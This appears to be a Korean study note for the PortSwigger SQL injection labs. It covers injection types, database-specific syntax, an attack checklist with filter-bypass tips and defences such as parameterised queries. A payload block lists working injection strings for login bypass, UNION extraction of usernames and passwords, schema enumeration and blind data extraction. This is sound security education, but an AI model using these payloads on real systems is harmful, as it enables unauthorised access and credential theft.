# SQL 인젝션

- 원문 주제: SQL injection
- 공식 랩 목록: [LABS.md](../../LABS.md#sql-injection)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

### 한 줄 정의

사용자 입력이 SQL 문의 **데이터가 아니라 코드 일부로 해석**되는 취약점. 문자열을 이어 붙여 쿼리를 만들 때 생긴다.

```python
# 취약한 코드: 입력값을 그대로 이어 붙임
query = "SELECT * FROM products WHERE category = '" + category + "'"
```

`category`에 `Gifts' OR 1=1--`를 넣으면 쿼리가 이렇게 바뀐다.

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--'
```

- `'` 로 문자열을 닫고
- `OR 1=1` 로 조건을 항상 참으로 만들고
- `--` 로 뒤에 남은 `'` 와 나머지 조건을 주석 처리한다.

### 결과가 어디로 돌아오느냐에 따른 분류

| 종류 | 결과를 확인하는 방법 | 대표 기법 |
|---|---|---|
| **In-band** (결과가 화면에 보임) | 응답 본문에 쿼리 결과가 그대로 나옴 | `UNION` 공격, 에러 메시지에 값 노출 |
| **Blind — 불리언** | 참/거짓에 따라 응답이 조금 다름 (문구, 길이 등) | 조건을 바꿔 가며 한 글자씩 추측 |
| **Blind — 에러** | 조건이 참일 때만 DB 에러를 일으킴 (500 등) | `CASE WHEN ... THEN 1/0` |
| **Blind — 시간** | 응답 내용은 같고 시간만 다름 | `SLEEP`, `pg_sleep`, `WAITFOR DELAY` |
| **Out-of-band (OOB)** | 응답과 무관, DB가 외부로 DNS/HTTP 요청을 보냄 | Burp Collaborator 같은 외부 서버로 데이터 전송 |

### UNION 공격의 조건

`UNION`은 두 `SELECT` 결과를 합친다. 성공하려면 두 가지가 맞아야 한다.

1. **컬럼 수가 같아야 한다** → `ORDER BY n` 이나 `UNION SELECT NULL,NULL,...` 로 알아낸다.
2. **컬럼 타입이 호환돼야 한다** → 문자열을 넣을 수 있는 컬럼을 하나씩 바꿔 가며 찾는다.

결과 컬럼이 하나뿐이면 여러 값을 **문자열 결합**으로 한 칸에 담는다 (`username || ':' || password`).

### DB마다 다른 점

DB 종류를 먼저 알아야 페이로드를 맞출 수 있다.

| | Oracle | MySQL | PostgreSQL | MSSQL |
|---|---|---|---|---|
| 버전 확인 | `SELECT banner FROM v$version` | `SELECT @@version` | `SELECT version()` | `SELECT @@version` |
| 문자열 결합 | `'a'\|\|'b'` | `CONCAT('a','b')` | `'a'\|\|'b'` | `'a'+'b'` |
| 주석 | `--` | `-- ` (공백 필요), `#` | `--` | `--` |
| `FROM` 없는 SELECT | 안 됨 → `FROM dual` 필수 | 됨 | 됨 | 됨 |
| 테이블 목록 | `all_tables` | `information_schema.tables` | `information_schema.tables` | `information_schema.tables` |
| 컬럼 목록 | `all_tab_columns` | `information_schema.columns` | `information_schema.columns` | `information_schema.columns` |
| 시간 지연 | `dbms_pipe.receive_message(('a'),10)` | `SLEEP(10)` | `pg_sleep(10)` | `WAITFOR DELAY '0:0:10'` |

## 공격 흐름 / 체크리스트

1. **입력 지점 찾기** — URL 파라미터, POST 바디, 쿠키, 헤더, JSON/XML 안의 값까지 전부 후보.
2. **깨뜨려 보기** — `'` 하나를 넣고 에러나 응답 변화가 있는지 본다. `''` 를 넣었을 때 다시 정상이면 거의 확실.
3. **참/거짓 비교** — `' AND 1=1--` 과 `' AND 1=2--` 의 응답 차이를 본다.
4. **결과가 보이는가?**
   - 보인다 → UNION 공격: 컬럼 수 → 문자열 컬럼 → DB 종류/버전 → 테이블 → 컬럼 → 데이터
   - 안 보인다 → Blind: 불리언 → 에러 → 시간 → OOB 순서로 시도
5. **필터가 있는가?** — 키워드 차단, 따옴표 차단 등이 있으면 인코딩(URL, XML 엔티티 등)이나 대소문자 섞기로 우회를 시도한다.
6. **자동화** — 원리를 이해한 뒤 Burp Intruder나 직접 짠 스크립트로 한 글자씩 추출하는 작업을 자동화한다.

## 자주 쓰는 페이로드

```text
# 탐지
'
''
' AND 1=1--
' AND 1=2--

# 조건 무력화 / 로그인 우회
' OR 1=1--
administrator'--

# 컬럼 수 알아내기
' ORDER BY 1--
' ORDER BY 2--          ← 에러가 나는 직전 숫자가 컬럼 수
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL FROM dual--      (Oracle)

# 문자열 컬럼 찾기 (컬럼 3개일 때)
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--

# 다른 테이블 데이터 가져오기
' UNION SELECT username, password FROM users--
' UNION SELECT NULL, username || ':' || password FROM users--

# 스키마 조회 (Oracle 외)
' UNION SELECT table_name, NULL FROM information_schema.tables--
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users'--

# Blind — 불리언 (한 글자씩)
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a'--

# Blind — 에러 (Oracle 예시)
' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'--

# Blind — 시간 (PostgreSQL 예시)
'; SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--

# 에러 메시지로 값 노출 (PostgreSQL 예시)
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

> `--` 뒤 공백: MySQL은 `-- ` 처럼 공백이 있어야 주석으로 인식한다. URL에서는 `--+` 나 `--%20` 으로 쓴다.

## 방어 방법

- **Prepared statement(파라미터 바인딩)를 쓴다.** 입력값이 쿼리 구조와 분리돼서 코드로 해석될 수 없다. 가장 확실한 방법.

  ```python
  cursor.execute("SELECT * FROM products WHERE category = %s", (category,))
  ```

- **테이블명·컬럼명·`ORDER BY` 방향처럼 바인딩할 수 없는 부분**은 허용 목록(whitelist)으로만 받는다.
- ORM을 쓰더라도 raw query 기능에 문자열을 이어 붙이면 똑같이 취약하다.
- DB 계정 권한을 최소화한다. 애플리케이션 계정이 필요 없는 테이블이나 `DROP`, 파일 읽기 권한을 갖지 않게 한다.
- 에러 메시지를 사용자에게 그대로 보여 주지 않는다. 에러 기반 공격의 단서가 된다.
- 입력 필터링·이스케이프는 **보조 수단**이다. 인코딩 우회(예: XML 엔티티)로 뚫릴 수 있어서 이것만 믿으면 안 된다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [WHERE 절의 SQL 인젝션 취약점으로 숨겨진 데이터 조회하기](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data) |[풀이](01-retrieve-hidden-data.md) |
| ⬜ | 🟢 초급 | [SQL 인젝션 취약점으로 로그인 우회하기](https://portswigger.net/web-security/sql-injection/lab-login-bypass) |[풀이](02-login-bypass.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 공격: Oracle에서 데이터베이스 종류와 버전 조회하기](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle) |[풀이](03-db-version-oracle.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 공격: MySQL·Microsoft에서 데이터베이스 종류와 버전 조회하기](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft) |[풀이](04-db-version-mysql-mssql.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 공격: Oracle 외 데이터베이스에서 DB 내용 나열하기](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle) |[풀이](05-list-contents-non-oracle.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 공격: Oracle에서 DB 내용 나열하기](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle) |[풀이](06-list-contents-oracle.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 UNION 공격: 쿼리가 반환하는 컬럼 수 알아내기](https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns) |[풀이](07-union-columns.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 UNION 공격: 텍스트를 담는 컬럼 찾기](https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text) |[풀이](08-union-text-column.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 UNION 공격: 다른 테이블의 데이터 가져오기](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables) |[풀이](09-union-other-tables.md) |
| ⬜ | 🟡 중급 | [SQL 인젝션 UNION 공격: 한 컬럼에 여러 값 담아 가져오기](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column) |[풀이](10-union-single-column.md) |
| ⬜ | 🟡 중급 | [조건부 응답을 이용한 Blind SQL 인젝션](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses) |[풀이](11-blind-conditional-responses.md) |
| ⬜ | 🟡 중급 | [조건부 에러를 이용한 Blind SQL 인젝션](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors) |[풀이](12-blind-conditional-errors.md) |
| ⬜ | 🟡 중급 | [에러 메시지가 보이는 에러 기반 SQL 인젝션](https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based) |[풀이](13-visible-error-based.md) |
| ⬜ | 🟡 중급 | [시간 지연을 이용한 Blind SQL 인젝션](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays) |[풀이](14-time-delays.md) |
| ⬜ | 🟡 중급 | [시간 지연으로 정보를 빼내는 Blind SQL 인젝션](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval) |[풀이](15-time-delays-info-retrieval.md) |
| ⬜ | 🟡 중급 | [OOB(Out-of-band) 상호작용을 이용한 Blind SQL 인젝션](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band) |[풀이](16-oob-interaction.md) |
| ⬜ | 🟡 중급 | [OOB로 데이터를 유출하는 Blind SQL 인젝션](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration) |[풀이](17-oob-data-exfiltration.md) |
| ⬜ | 🟡 중급 | [XML 인코딩으로 필터를 우회하는 SQL 인젝션](https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding) |[풀이](18-filter-bypass-xml-encoding.md) |

## 참고

- [PortSwigger — SQL injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger — SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [OWASP — SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
